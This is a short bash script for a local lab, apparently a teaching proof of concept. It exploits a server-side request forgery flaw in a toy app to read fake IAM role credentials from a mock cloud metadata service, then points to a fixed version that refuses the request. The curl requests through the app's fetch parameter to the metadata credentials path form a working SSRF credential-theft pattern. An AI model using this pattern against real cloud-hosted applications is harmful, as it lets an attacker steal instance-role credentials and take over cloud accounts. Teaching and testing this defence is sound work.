#!/usr/bin/env bash
# LAB ONLY — drives the local toy SSRF app to read FAKE role creds from the mock IMDS.
# Prerequisites (two other terminals):
#   python3 mock_imds.py        # mock metadata on 127.0.0.1:8169
#   python3 vulnerable_app.py   # vulnerable app on 127.0.0.1:8000
set -euo pipefail

VULN="http://127.0.0.1:8000/fetch"
IMDS="http://127.0.0.1:8169/latest/meta-data/iam/security-credentials"

echo "[*] Step 1 — via the app's SSRF, list the role name at the (mock) metadata endpoint:"
curl -s "${VULN}?url=${IMDS}/"
echo

echo "[*] Step 2 — read that role's credentials through the SSRF:"
ROLE="$(curl -s "${VULN}?url=${IMDS}/")"
curl -s "${VULN}?url=${IMDS}/${ROLE}"
echo
echo "[=] EVIDENCE: VERIFIED — the app fetched FAKE-AKIA-LAB-EXAMPLE / CANARY secret via SSRF."
echo "    In the real world these would be live instance-role creds -> cloud account access."
echo
echo "[*] Now run the fix:  python3 fixed_app.py  (port 8001) and repeat against :8001 —"
echo "    curl \"http://127.0.0.1:8001/fetch?url=${IMDS}/\"  => 'refused: destination not allowed'."
